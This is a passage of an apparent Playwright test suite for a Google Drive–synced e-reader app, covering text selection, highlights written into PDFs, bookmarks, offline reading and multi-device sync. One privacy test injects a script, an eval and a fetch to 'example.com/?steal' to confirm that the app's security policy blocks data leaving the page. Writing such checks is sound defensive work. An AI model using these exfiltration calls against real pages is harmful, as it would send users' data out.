  let out = '%PDF-1.4\n'; const at = obj.map((o, i) => { const p = out.length; out += `${i + 1} 0 obj\n${o}\nendobj\n`; return p; }), x = out.length; out += `xref\n0 ${obj.length + 1}\n0000000000 65535 f \n${at.map((p) => String(p).padStart(10, '0') + ' 00000 n \n').join('')}trailer<</Size ${obj.length + 1}/Root 1 0 R>>\nstartxref\n${x}\n%%EOF`;
  put({ id: 'tables', name: 'Tables.pdf', mimeType: 'application/pdf', body: Buffer.from(out, 'latin1') });
  const a = await device('A', { width: 601, height: 1007 }); await open(a, 'Tables.pdf'); await shown(a); await a.waitForTimeout(500);
  const holes = await a.evaluate(async () => { const R = __ns.R, bad = []; for (let n = R.sec.a; n <= R.sec.b; n++) { const raw = await R.x.raw(n), got = new Uint8Array(raw.text.length + 2); for (const s of R.spans) if (s._t && s._pos[0] === n) got.fill(1, s._pos[1], s._pos[1] + s._t.length); let m = ''; for (let i = 0; i < raw.text.length; i++) if (!got[i] && /\S/.test(raw.text[i])) m += raw.text[i]; if (m) bad.push(n + ':' + m.slice(0, 60)); } return bad.join(); });
  check('every word of every page can be chosen', !holes, holes);
  const fit = await a.evaluate(() => { let w = 0, n = 0; for (const f of __ns.R.figs) { const b = f._b, box = f.querySelector('.pic').getBoundingClientRect(), k = box.width / (b.x1 - b.x0), e = [...f.querySelectorAll('.tl>span')]; let i = 0; for (const r of b.rows || []) for (const s of r.segs) { if (!s.t.trim()) continue; const g = document.createRange(), t = e[i++].firstChild; g.setStart(t, 0); g.setEnd(t, t.length - 1); const q = g.getBoundingClientRect(); n++; w = Math.max(w, Math.abs(q.left - box.left - (s.x0 - b.x0) * k), Math.abs(q.right - box.left - (s.x1 - b.x0) * k)); } } return [n, w]; });
  check('the words lie exactly over the print', fit[0] >= 15 && fit[1] < 1.5, fit.join());
  const goTo = (q) => a.evaluate((q) => { const s = __ns.R.spans.find((x) => x._t?.includes(q)), b = document.querySelector('#book'), l = s.getBoundingClientRect().left - b.getBoundingClientRect().left + b.scrollLeft, n = Math.floor(l / __ns.R.W); while (__ns.R.page < n) { __ns.turn(1); __turnDone(); } while (__ns.R.page > n) { __ns.turn(-1); __turnDone(); } }, q).then(() => a.waitForTimeout(500));
  const spot = (q, word = q) => a.evaluate(([q, word]) => { const s = __ns.R.spans.find((x) => x._t?.includes(q)), w = document.createTreeWalker(s, 4); let n, k = s._t.indexOf(q) + q.indexOf(word) + Math.floor(word.length / 2); while ((n = w.nextNode()) && k >= n.length) k -= n.length; const r = document.createRange(); r.setStart(n, k); r.setEnd(n, k + 1); const b = r.getBoundingClientRect(); return [b.left + b.width / 2, b.top + b.height / 2]; }, [q, word]);
  const ev = (t, x, y) => a.evaluate(([t, x, y]) => { const on = __ns.R.mode === 'page' ? '#orig' : '#book', e = document.elementFromPoint(x, y); (e?.closest(on) ? e : document.querySelector(on)).dispatchEvent(new PointerEvent(t, { pointerId: 1, isPrimary: true, clientX: x, clientY: y, pointerType: 'touch', bubbles: true })); }, [t, x, y]);
  const hold = async (x, y, to) => { await ev('pointerdown', x, y); await a.waitForTimeout(700); if (to) for (const f of [.3, .6, 1]) await ev('pointermove', x + (to[0] - x) * f, y + (to[1] - y) * f); await ev('pointerup', ...(to || [x, y])); await a.waitForTimeout(350); };
  const marks = () => a.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').sort((x, y) => x.at - y.at));
  await goTo('129.25'); await hold(...await spot('129.25'), await spot('0.35')); check('press and slide chooses words inside a table', await a.evaluate(() => /^129\.25\s+0\.31\s+1998\s+138\.69\s+0\./.test(String(getSelection()))), await a.evaluate(() => String(getSelection()))); await shot(a, 'select-table');
  await a.click('#sel .dot.y'); await hold(...await spot('0.31')); await a.click('#sel [aria-label="Underline"]'); let m = await marks(); check('a mark in a table keeps its words', m.length === 2 && m[0].q === '129.25 0.31 1998 138.69 0.35' && m[1].u && m[1].q === '0.31', JSON.stringify(m.map((q) => q.q)));
  const looks = {}; for (const look of ['paper', 'white', 'sepia', 'night', 'black', 'kindle', 'ink']) looks[look] = await a.evaluate((l) => { const was = document.documentElement.dataset.paper; document.documentElement.dataset.paper = l; const u = document.querySelector('#flow mark.u'), c = getComputedStyle(u), y = getComputedStyle(u.closest('mark.y')); const ok = c.textDecorationLine.includes('underline') && !/, 0\)|transparent/.test(c.textDecorationColor) && parseFloat(c.textDecorationThickness) >= 2 && !/, 0\)|transparent/.test(y.backgroundColor); document.documentElement.dataset.paper = was; return ok; }, look);
  check('an underline shows in every look, also on a highlight', Object.values(looks).every(Boolean), JSON.stringify(looks));
  await hold(...await spot('0.31')); await a.click('#sel [aria-label="Underline"]'); check('the same button again takes the underline off', (await marks()).length === 1 && !await a.evaluate(() => document.querySelector('#flow mark.u')));
  // whole words, whatever letter the finger stopped on
  await goTo('Sentence 1.3 explains'); await a.evaluate(() => { const s = __ns.R.spans.find((x) => x._t?.includes('Sentence 1.3 explains')), t = document.createTreeWalker(s, 4).nextNode(), r = document.createRange(), i = t.data.indexOf('production of divers'); r.setStart(t, i); r.setEnd(t, i + 'production of divers'.length); getSelection().removeAllRanges(); getSelection().addRange(r); }); await a.waitForTimeout(400); await a.click('#sel .dot.g'); m = await marks(); check('a mark takes in whole words', m.at(-1).q === 'reproduction of diversified', m.at(-1).q);
  // the word that was pressed stays in when the finger slides backwards (Android drops it), and can still be let go of with the handles
  const slide = (q, handles) => a.evaluate(async ([q, handles]) => { const s = __ns.R.spans.find((x) => x._t?.includes(q)), t = document.createTreeWalker(s, 4).nextNode(), b = document.querySelector('#book'), at = (w) => t.data.indexOf(w), put = (i, j) => { const r = document.createRange(); r.setStart(t, i); r.setEnd(t, j); getSelection().removeAllRanges(); getSelection().addRange(r); }, rest = (ms) => new Promise((r) => setTimeout(r, ms)), w = at('diversified');
    getSelection().removeAllRanges(); await rest(250); b.dispatchEvent(new PointerEvent('pointerdown', { pointerId: 1, isPrimary: true, clientX: 300, clientY: 300, pointerType: 'touch' })); b.dispatchEvent(new MouseEvent('contextmenu', { bubbles: true })); put(w, w + 11); await rest(30); b.dispatchEvent(new PointerEvent('pointercancel', { pointerId: 1, isPrimary: true, pointerType: 'touch' })); put(at('explains'), w - 1); await rest(30); b.dispatchEvent(new MouseEvent('contextmenu', { bubbles: true })); await rest(260);
    if (handles) { put(at('the'), w - 1); await rest(260); } document.querySelector('#sel .dot.y').click(); return [...__ns.S.marks.values()].filter((m) => m.t === 'hl').sort((x, y) => x.at - y.at).at(-1).q; }, [q, handles]);
  const slid = [await slide('Sentence 1.4 explains'), await slide('Sentence 1.5 explains', true)];
  check('the pressed word stays in the passage', slid[0] === 'explains the reproduction of diversified' && slid[1] === 'the reproduction of', JSON.stringify(slid));
  // the last line of a page, and on to the next one
  const last = () => a.evaluate(() => { const b = document.querySelector('#book').getBoundingClientRect(), v = __ns.R.spans.filter((x) => x._t && !x._over && [...x.getClientRects()].some((r) => r.left >= b.left && r.left < b.right)); let y = 0, at = null; for (const s of v) for (const r of s.getClientRects()) if (r.left < b.right && r.left >= b.left && r.bottom > y) { y = r.bottom; at = [r.left + 30, r.top + r.height / 2]; } return at; });
  await a.waitForTimeout(500); await hold(...await last()); const bar = await a.evaluate(() => { const b = document.querySelector('#sel').getBoundingClientRect(), s = getSelection().getRangeAt(0).getBoundingClientRect(); return b.height > 30 && (b.bottom < s.top || b.top > s.bottom); }); check('the bar never lies on the chosen words', bar); await shot(a, 'select-bottom');
  const p0 = await a.evaluate(() => __ns.R.page), first = await a.evaluate(() => String(getSelection()).trim()); await a.click('#sel .more'); await a.waitForFunction((p) => __ns.R.page === p + 1 && document.querySelector('#flow mark.grow') && !document.querySelector('.turn-layer'), p0); await a.waitForTimeout(200); await shot(a, 'select-next');
  const t2 = await a.evaluate(() => { const b = document.querySelector('#book').getBoundingClientRect(), s = __ns.R.spans.find((x) => x._t && !x._over && x.getClientRects()[0]?.left >= b.left && x.getClientRects()[0].top > 200 && /capital/.test(x._t)); return s._t; }); const w2 = await spot(t2, 'capital'); await ev('pointerdown', ...w2); await ev('pointerup', ...w2); await a.waitForTimeout(300); await a.click('#sel .dot.b'); m = await marks(); const g = m.at(-1);
  check('a passage goes on over the page', g.c === 'b' && g.q.startsWith(first) && g.q.endsWith('capital') && g.q.length > 100 && !await a.evaluate(() => document.querySelector('#flow mark.grow')), JSON.stringify([first, g.q.slice(0, 60), g.q.slice(-40)]));
  const on2 = await a.evaluate(() => [...new Set([...document.querySelectorAll('#flow mark.b')].flatMap((e) => [...e.getClientRects()].map((r) => Math.floor((r.left + document.querySelector('#book').scrollLeft) / __ns.R.W))))].join()); check('and shows on both pages', on2 === `${p0},${p0 + 1}`, on2 + ' of ' + p0 + ' ' + JSON.stringify([g.p, g.o, g.p2, g.o2]));
  // from one group of pages into the next
  await a.evaluate(async () => { const R = __ns.R; while (R.k === 0 && R.page < R.pages - 1) { await __ns.turn(1); __turnDone(); } }); await a.waitForTimeout(500); await hold(...await last()); await a.click('#sel .more'); await a.waitForFunction(() => __ns.R.k === 1 && document.querySelector('#flow mark.grow')); await a.waitForTimeout(700); await a.click('#sel .dot.r'); m = await marks(); check('also from one part of the book into the next', m.at(-1).p === 8 && m.at(-1).p2 === 9 && m.at(-1).q.includes('Sentence 9.1 explains'), JSON.stringify([m.at(-1).p, m.at(-1).p2, m.at(-1).q.slice(-60)]));
  // a page that is only a picture offers to be read, also when a stamp on it is real print
  await a.evaluate(() => { __ns.R.pos = { p: 4, o: 0 }; }); await a.evaluate(() => document.querySelector('#mode [data-m=page]').click()); await a.waitForFunction(() => __ns.R.shown === 4 && __ns.R.on?.p === 4); await a.waitForTimeout(400); await hold(300, 480); check('a picture of a page offers to be read', /This page is a picture/.test(await a.locator('#sheet').innerText()) && await a.locator('#sheet').isVisible()); await a.evaluate(() => __back());
  // the original page: a press beside a word or between two lines takes the nearest one
  await a.evaluate(() => { __ns.R.pos = { p: 1, o: 0 }; document.querySelector('#mode [data-m=book]').click(); document.querySelector('#mode [data-m=page]').click(); }); await a.waitForFunction(() => __ns.R.shown === 1 && __ns.R.on?.p === 1); await a.waitForTimeout(500);
  const gap = await a.evaluate(async () => { const raw = await __ns.R.x.raw(1), r = raw.rows.find((q) => q.t.includes('Sentence 1.4')), s = document.querySelector('#stage').getBoundingClientRect(), k = s.width / __ns.R.pw; return [s.left + (r.x1 + 12) * k, s.top + (r.y + r.size * .3) * k]; }); await hold(...gap); check('on the original page the nearest word is taken', await a.evaluate(() => document.querySelectorAll('#stage .pick').length > 0) && !await a.evaluate(() => document.querySelector('#sel').hidden)); await a.click('#sel .dot.y'); check('and marked', /^care/.test((await marks()).at(-1).q), (await marks()).at(-1).q);
},
// what the app writes into the PDF looks right in Google Drive itself, and a book on this device opens at once, however slow Drive is
async quick() {
  const a = await device('A'), b = await device('B'); await open(a, 'Finance'); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a);
  await mark(a, 9, 1); await mark(a, 9, 2); await a.evaluate(async () => { const S = __ns.S, [k, m] = [...S.marks].filter(([, x]) => x.t === 'hl')[1]; await S.save('marks', k, { ...m, c: 'g', n: 'Ask about this (now)' }); }); await back(a); await idle(a);
  const kinds = async () => a.evaluate(async (u8) => { await new Promise((ok) => { if (window.PDFLib) return ok(); const s = document.createElement('script'); s.src = './pdf-lib.min.js'; s.onload = ok; document.head.append(s); }); const L = PDFLib, d = await L.PDFDocument.load(new Uint8Array(u8)), out = []; for (const p of d.getPages()) for (const x of p.node.Annots()?.asArray() || []) { const e = d.context.lookup(x), g = (k) => e.lookup(L.PDFName.of(k)), ap = d.context.lookup(g('AP').get(L.PDFName.of('N'))); out.push([g('Subtype').asString(), g('Contents')?.decodeText?.() || '', new TextDecoder().decode(ap.contents).trim(), String(g('C'))]); } return out; }, [...D.get('one').body]);
  let k = await kinds(); check('highlights are written the way Drive shows in colour', k.filter((x) => x[0] === '/Squiggly' && / f$/.test(x[2])).length === 2 && k.some((x) => x[3].includes('0.65')), JSON.stringify(k)); check('only the words about a mark become a comment, with no second coat of colour', k.filter((x) => x[0] === '/Highlight').length === 1 && k.some((x) => x[0] === '/Highlight' && x[1] === 'Ask about this (now)' && !x[2]), JSON.stringify(k));
  // a file an older version wrote: written once more by itself, silently, with the same marks
  await a.evaluate(async () => { const S = __ns.S, [id, x] = [...S.books][0]; x.drive.w = 1; await S.save0('books', id, x, true); }); const n0 = log.filter((l) => l.startsWith('PUT') || l.includes('/up/')).length, all = () => a.evaluate(() => JSON.stringify([...__ns.S.marks].map(([k, m]) => [k, m.c, m.n, m.q, m.updated]).sort())), was = await all(); D.get('one').body = Buffer.from(D.get('one').body); await a.evaluate(() => { document.querySelector('#toast')?.replaceChildren(); return __ns.brighten(); }); await idle(a);
  check('older highlights are written again by themselves', log.filter((l) => l.startsWith('PUT') || l.includes('/up/')).length > n0 && await a.evaluate(() => [...__ns.S.books.values()][0].drive.w) === 2); check('without touching a mark', await all() === was); const n1 = log.length; await a.evaluate(() => __ns.brighten()); await a.waitForTimeout(200); check('and only once', !log.slice(n1).some((l) => l.includes('/up/')));
  // Drive answers after 6 seconds: the book is there at once and everything works meanwhile
  await sync(a); await sync(b); slow = 6000; await a.waitForFunction(() => !__ns.Cloud.state.busy); await a.evaluate(() => { __ns.Cloud.state.at = 0; }); let t = Date.now(); await a.locator('#grid .open').first().click(); await shown(a); await a.waitForFunction(() => __ns.R.spans?.some((s) => s._t)); t = Date.now() - t; check('a slow Drive does not keep you waiting', t < 2500 * (+process.env.SLOW || 1), t + ' ms');
  const c0 = await a.evaluate(() => __ns.S.marks.size); await a.evaluate(() => { const R = __ns.R; R.pos0 = R.page; }); await mark(a, 6, 4); check('marking works while Drive is still thinking', await a.evaluate(() => __ns.S.marks.size) === c0 + 1); await a.evaluate(() => __ns.turn(1)); await a.waitForFunction(() => __ns.R.page > (__ns.R.pos0 || 0), null, { timeout: 2500 }).then(() => check('and so does turning the page', true), () => check('and so does turning the page', false)); await back(a); slow = 0; await a.waitForTimeout(300); await idle(a);
  // the other device read on: its place is taken when nothing was touched here, else a button leads there
  await sync(b); await b.locator('#grid .open').first().click(); await shown(b); const to = async (p, n) => { await p.evaluate((n) => { document.querySelector('#scrub').onchange({ target: { value: n } }); }, n); await p.waitForFunction((n) => __ns.R.pos.p === n, n); await p.waitForTimeout(300); }; await to(b, 6); await back(b); await idle(b); await sync(b);
  slow = 700; await a.waitForFunction(() => !__ns.Cloud.state.busy); await a.evaluate(() => { __ns.Cloud.state.at = 0; }); await a.locator('#grid .open').first().click(); await shown(a); await a.waitForFunction(() => __ns.R.pos.p === 6, null, { timeout: 15000 }).catch(() => {}); check('the place from the other device is taken over', await a.evaluate(() => __ns.R.pos.p) === 6, await a.evaluate(() => JSON.stringify(__ns.R.pos))); slow = 0; await back(a); await idle(a); await sync(a); await sync(b);
  await b.locator('#grid .open').first().click(); await shown(b); await to(b, 2); await back(b); await idle(b); await sync(b); slow = 1500; await a.waitForFunction(() => !__ns.Cloud.state.busy); await a.evaluate(() => { __ns.Cloud.state.at = 0; }); await a.locator('#grid .open').first().click(); await shown(a); await a.evaluate(() => { dispatchEvent(new PointerEvent('pointerdown')); }); await a.waitForFunction(() => { const e = document.querySelector('#back,.back'); return __ns.R.hist?.some((h) => h.p === 2); }, null, { timeout: 40000 }).catch(() => {}); check('touched already: you stay, and a button leads there', await a.evaluate(() => __ns.R.pos.p !== 2 && __ns.R.hist?.some((h) => h.p === 2)), await a.evaluate(() => JSON.stringify([__ns.R.pos, __ns.R.hist]))); check('the unmoved page is not kept over it', await a.evaluate(() => __ns.S.books.get(__ns.R.id).pos.p) === 2); await to(a, 2); await to(a, 6); await a.waitForTimeout(2800); check('there and quickly back again is kept', await a.evaluate(() => __ns.S.books.get(__ns.R.id).pos.p) === 6); slow = 0; await back(a); await idle(a);
  // the bookmark button shows what it did, finds its page again and takes the bookmark off, on every page of a section and in both views
  await a.locator('#grid .open').first().click(); await shown(a); const bm = () => a.evaluate(() => [!document.querySelector('#ribbon').hidden, document.querySelector('#top .mk').classList.contains('kept'), __ns.S.marksOf(__ns.R.id, 'bm').length].join()), tap = async () => { await a.evaluate(() => document.querySelector('#top .mk').click()); await a.waitForTimeout(40); }, go = async (d) => { await a.evaluate((d) => __ns.turn(d), d); await a.waitForTimeout(650); }, wrong = []; await a.evaluate(async () => { const R = __ns.R; R.pos = { p: 1, o: 0 }; document.querySelector('#scrub').onchange({ target: { value: 1 } }); }); await a.waitForFunction(() => __ns.R.pos.p === 1 && __ns.R.page === 0); await a.waitForTimeout(400);
  for (let i = 0; i < 4; i++) { const r = [await bm()]; await tap(); r.push(await bm()); await go(1); r.push(await bm()); await go(-1); r.push(await bm()); await tap(); r.push(await bm()); await go(1); if (r.join('|') !== 'false,false,0|true,true,1|false,false,1|true,true,1|false,false,0') wrong.push(i + ': ' + r.join(' | ')); } check('a bookmark is shown, found again and taken off on every page', !wrong.length, wrong.join('\n'));
  await a.evaluate(() => document.querySelector('#mode [data-m=page]').click()); await a.waitForFunction(() => __ns.R.mode === 'page' && __ns.R.on); await tap(); const pg = [await bm()]; await tap(); pg.push(await bm()); check('and on the original page', pg.join('|') === 'true,true,1|false,false,0', pg.join('|')); check('a word says what happened', (await a.locator('#toast').innerText()) === 'Bookmark removed'); await back(a); await idle(a);
  // Drive cannot be reached at all: the copy opens and stays usable
  await a.waitForFunction(() => !__ns.Cloud.state.busy); await a.evaluate(() => { __ns.Cloud.state.at = 0; }); down = true; t = Date.now(); await a.locator('#grid .open').first().click(); await shown(a); t = Date.now() - t; check('without Drive the book opens at once too', t < 2500 * (+process.env.SLOW || 1), t + ' ms'); down = false; await back(a); await idle(a);
},
async sync() {
  const a = await device('A'); await shot(a, '01-empty');
  await a.click('#add'); await btn(a, 'Google Drive').click(); await a.waitForSelector('#sheet button.it'); await shot(a, '02-browse'); check('files of other kinds are shown but cannot be opened', await btn(a, 'data.zip').isDisabled());
  await btn(a, 'Finance').click(); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a); check('a PDF two folders down opens', (await a.locator('#flow').innerText()).includes('Working capital')); await shot(a, '03-book');
  await mark(a); await a.evaluate(() => document.querySelector('[aria-label="Bookmark"]').click()); await back(a); await idle(a); check('highlight saved inside the PDF in Drive', D.get('one').body.includes('NightstandMarks') && D.get('one').body.includes('/Squiggly')); await sync(a); check('library file written', Object.keys(lib().books).length === 1 && Object.values(lib().marks).length === 2);
  const b = await device('B'); await sync(b); check('second device gets the book', await b.locator('#grid .bk').count() === 1);
  await a.click('#now'); await shown(a); await a.evaluate(async () => { document.querySelector('#scrub').value = 7; document.querySelector('#scrub').onchange({ target: { value: 7 } }); }); await a.waitForFunction(() => __ns.R.pos.p === 7); await a.waitForTimeout(300); await back(a); await sync(a); const before = md5(D.get('one').body);
  await b.evaluate(() => { __ns.Cloud.state.at = 0; }); await b.locator('#grid .open').first().click(); await shown(b); check('the page reached on one device opens on the other', await b.evaluate(() => __ns.R.pos.p) === 7, await b.evaluate(() => JSON.stringify(__ns.R.pos))); check('highlight and bookmark on the second device', await b.evaluate(() => __ns.S.marksOf(__ns.R.id).length) === 2); check('turning pages does not rewrite the PDF', md5(D.get('one').body) === before);
  await b.evaluate(() => { document.querySelector('#scrub').onchange({ target: { value: 1 } }); }); await b.waitForFunction(() => __ns.R.pos.p === 1); await b.evaluate(() => { const m = [...__ns.S.marks].find(([, x]) => x.t === 'hl'); return __ns.S.remove('marks', m[0]); }); await back(b); await idle(b); await sync(b); await sync(a); check('a highlight removed on one device goes on the other', await a.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').length) === 0); await a.click('#now'); await shown(a); check('and does not come back from the PDF', await a.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').length) === 0); await back(a);
  // both mark at the same time
  for (const p of [a, b]) { await p.locator('#grid .open').first().click(); await shown(p); } await mark(a, 5); await mark(b, 9); await back(a); await idle(a); await back(b); await idle(b); await sync(a); await sync(b); await sync(a); const two = (p) => p.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').length); check('marks made on both devices at once are all kept', await two(a) === 2 && await two(b) === 2, `${await two(a)} ${await two(b)}`);
  const quiet = log.length; for (let i = 0; i < 3; i++) { await sync(a); await sync(b); } await a.waitForTimeout(500); if (process.env.WHY) console.log(JSON.stringify(lib()).slice(0, 3000)); check('devices in step stop writing', !log.slice(quiet).some((l) => /^(PATCH|PUT|POST)/.test(l)), log.slice(quiet).filter((l) => /^(PATCH|PUT|POST)/.test(l)).join());
},
async formats() {
  const a = await device('A'), b = await device('B');
  await open(a, 'Lamp.epub'); await shown(a); await shot(a, '04-epub'); check('EPUB opens with its title', (await a.locator('#top b').textContent()) === 'The Lamp Keeper'); check('EPUB contents', await a.evaluate(() => __ns.R.toc.map((t) => t.d + t.t).join()) === '0One,1Middle,0Two', await a.evaluate(() => JSON.stringify(__ns.R.toc))); check('spaces around italics kept', (await a.locator('#flow').innerText()).includes('on the northern rocks')); await mark(a, 7);
  await open(a, 'Plain.txt'); await shown(a); check('text file opens', (await a.locator('#flow').innerText()).includes('Second paragraph')); await back(a);
  await open(a, 'Essay'); await btn(a, 'Make a PDF').click(); await shown(a); const made = [...D.values()].find((f) => f.appProperties?.nsFrom); check('Word file becomes a PDF in the Nightstand folder, helper copy removed', made?.name === "Essay's end.pdf" && D.get(made.parents[0]).name === 'Nightstand' && ![...D.values()].some((f) => f.copyOf)); await back(a); await open(a, 'Essay'); await shown(a); check('opening it again uses the same PDF', [...D.values()].filter((f) => f.appProperties?.nsFrom).length === 1); await back(a);
  await a.click('#add'); await btn(a, 'Google Drive').click(); await btn(a, 'Shared with me').click(); await btn(a, 'Shared.pdf').click(); await shown(a); await mark(a, 4); await btn(a, 'Save a copy in my Drive').click(); await a.waitForFunction(() => !document.querySelector('#rd').hidden && document.querySelector('#wait').hidden && !__ns.S.books.get(__ns.R.id)?.drive.off, null, { timeout: 15000 }); await shown(a); await back(a); await idle(a); const cp = [...D.values()].find((f) => f.name === 'Shared.pdf' && f.id !== 'ro'); check('a read-only file is copied with its notes', cp?.body.includes('/Squiggly') && !D.get('ro').body.includes('NightstandMarks'));
  await a.locator('#grid .open', { hasText: 'Lamp' }).click(); await shown(a); await a.evaluate(() => document.querySelector('#scrub').onchange({ target: { value: 1 } })); await a.waitForFunction(() => __ns.R.pos.p === 1); await a.evaluate(() => { window.said = []; Native.speak = (id, t) => { said.push(t); setTimeout(() => window.__spoke(id, true), 15); }; document.querySelector('[aria-label="Listen"]').click(); }); await a.waitForFunction(() => said.length > 60); check('reading aloud goes sentence by sentence and turns pages', await a.evaluate(() => said.includes('Nobody asked why.') && __ns.R.page > 0)); await shot(a, '06-listen'); await a.evaluate(() => __back()); check('back stops the voice', await a.evaluate(() => !__ns.R.speak && !!__ns.R.id)); await back(a);
  await a.locator('.bk', { hasText: 'Lamp' }).locator('.ic').click(); await btn(a, 'Remove from library').click(); await btn(a, 'Tap again').click(); await a.waitForTimeout(300); await sync(a); await sync(b); check('removed book leaves the other device', !(await b.locator('#grid').innerText()).includes('Lamp')); check('the file itself stays', D.has('epub')); await open(a, 'Lamp.epub'); await shown(a); check('opened again, its notes are back', await a.evaluate(() => __ns.S.marksOf(__ns.R.id, 'hl').length) === 1); await back(a);
},
async scan() {
  const a = await device('A');
  await open(a, 'Scan.pdf'); await shown(a); await a.evaluate(() => __ns.scanPages(1, 1)); await shot(a, '05-scan'); check('words on a scan are read', (await a.locator('#flow').innerText()).includes('harbour master kept a careful ledger'), (await a.locator('#flow').innerText()).slice(0, 200)); await mark(a, 11); await back(a); await idle(a); check('a scan can be highlighted in the PDF', D.get('scan').body.includes('/Squiggly'));
  await a.click('#libNotes'); await a.waitForSelector('#sheet .it'); await shot(a, '08-notes'); check('notes from all books', await a.locator('#sheet .it').count() >= 1); await a.locator('#sheet .it').first().click(); await shown(a); await back(a);
  const w = await device('W', { width: 850, height: 390 }); await open(w, 'Scan.pdf'); await shown(w); await w.evaluate(() => document.querySelector('[data-m="page"]').click()); await w.waitForTimeout(700); await shot(w, '09-landscape'); check('sideways page fills the width', await w.evaluate(() => document.querySelector('#stage').clientWidth) > 780);
},
async private() { // nothing leaves the device while reading, and the dictionary needs no internet
  const p = await device('P'), out = []; await open(p, 'Lamp.epub'); await shown(p); await p.waitForTimeout(500); p.on('request', (r) => { if (!r.url().startsWith(HOME) && !/^(blob|data):/.test(r.url())) out.push(r.url()); });
  const ask = (w) => p.evaluate(async (x) => { const { lookup } = await import('./dict.js'); return JSON.stringify(await lookup(x)); }, w); await p.evaluate(() => Object.defineProperty(navigator, 'onLine', { get: () => false })); for (const w of ['depreciation', 'amortisation', 'ledgers', 'went', 'equity', 'zeppelin']) { const r = await ask(w); check('dictionary without internet: ' + w, r.length > 40, r); }
  await p.evaluate(() => { const s = __ns.R.spans.filter((x) => x._t)[1], t = document.createTreeWalker(s, 4).nextNode(), r = document.createRange(), i = t.data.indexOf('keeper'); r.setStart(t, i); r.setEnd(t, i + 6); getSelection().removeAllRanges(); getSelection().addRange(r); }); await p.waitForSelector('#def li'); check('meaning shown beside the word', (await p.locator('#def').innerText()).toLowerCase().includes('keeper')); await shot(p, '11-meaning'); check('nothing was sent anywhere', !out.length, out.join());
  const evil = await p.evaluate(async () => { const r = {}; r.send = await fetch('https://example.com/?steal').then(() => 'sent', () => 'blocked'); const s = document.createElement('script'); s.textContent = 'window.pwned = 1'; document.head.append(s); r.script = window.pwned ? 'ran' : 'blocked'; r.eval = await new Promise((k) => setTimeout(() => { try { (0, eval)('1'); k('ran'); } catch { k('blocked'); } }, 0)); const f = document.createElement('iframe'); f.src = 'https://example.com/'; document.body.append(f); await new Promise((k) => setTimeout(k, 300)); f.remove(); return r; }); check('a hostile script could not run or send data out', evil.send === 'blocked' && evil.script === 'blocked' && evil.eval === 'blocked', JSON.stringify(evil)); errs.splice(0, errs.length, ...errs.filter((e) => !/Content Security Policy|violates|Access is denied for this document/.test(e)));
},
async offline() { // read and mark with no internet, close the app, come back online
  const a = await device('A'), b = await device('B'); await open(a, 'Lamp.epub'); await shown(a); await back(a); await open(a, 'Finance').catch(() => {}); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a); await back(a); await idle(a); await sync(a);
  await sync(b); await b.waitForFunction(() => [...__ns.S.books.values()].length === 2 && [...__ns.S.books.values()].every((x) => x.drive.sha), null, { timeout: 15000 }); check('books from the other device are downloaded ahead', true);
  down = true; const was = md5(D.get('one').body); for (const [p, line] of [[a, 1], [b, 3]]) { await p.reload(); await p.waitForFunction(() => window.__ns?.S.booted); await p.locator('#grid .open', { hasText: 'One' }).click(); await shown(p); await mark(p, 5, line); await p.evaluate(() => document.querySelector('[aria-label="Bookmark"]').click()); await back(p); }
  await a.waitForTimeout(500); check('opens and takes marks with no internet, on both devices', await a.evaluate(() => __ns.S.marks.size) === 2 && await b.evaluate(() => __ns.S.marks.size) === 2 && md5(D.get('one').body) === was); await a.reload(); await a.waitForFunction(() => window.__ns?.S.booted); check('marks survive closing the app offline', await a.evaluate(() => __ns.S.marks.size) === 2);
  down = false; for (const p of [a, b]) { await p.evaluate(() => __online()); await p.waitForTimeout(1800); await idle(p); } await sync(a); await sync(b); await sync(a); const n = (p) => p.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').length); check('back online: both devices have both highlights', await n(a) === 2 && await n(b) === 2, `${await n(a)} ${await n(b)}`); await a.evaluate(() => __ns.pushAll()); await idle(a); await a.evaluate(() => __ns.look(true)); await b.evaluate(() => __ns.look(true)); await idle(b); check('and the PDF in Drive has them', D.get('one').body.includes('/Squiggly') && md5(D.get('one').body) !== was);
  // a PDF imported from the phone with no internet
  down = true; await a.evaluate(async (bytes) => { const S = __ns.S, blob = new Blob([new Uint8Array(bytes)], { type: 'application/pdf' }); await S.putFile('n-phone', blob); await S.save('books', 'n-phone', { title: 'From phone', pages: 14, size: blob.size, added: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { uri: 'content://x/1', title: 'From phone.pdf', place: 'this phone', sha: 'z', mod: 1, saved: Date.now() } }); await S.save('marks', 'ph1', { t: 'hl', book: 'n-phone', p: 1, o: 0, p2: 1, o2: 9, c: 'y', n: 'mine', q: 'Chapter 1', at: 1 }); }, [...T('one.pdf')]); await a.evaluate(() => __ns.pushAll()); check('phone book waits while offline', await a.evaluate(() => __ns.S.books.has('n-phone')));
  down = false; await a.evaluate(() => __ns.pushAll()); await idle(a); const up = [...D.values()].filter((f) => f.name === 'From phone.pdf'); check('phone book goes to Drive with its notes once online', up.length === 1 && up[0].body.includes('NightstandMarks') && up[0].body.includes('/Squiggly')); await a.evaluate(() => __ns.pushAll()); await sync(a); await sync(b); check('only once, and it reaches the other device', [...D.values()].filter((f) => f.name === 'From phone.pdf').length === 1 && (await b.locator('#grid').innerText()).includes('From phone') && await b.evaluate(() => [...__ns.S.marks.values()].some((m) => m.n === 'mine')));
  // the app is closed after the upload but before the move is finished; and a book opened during the move
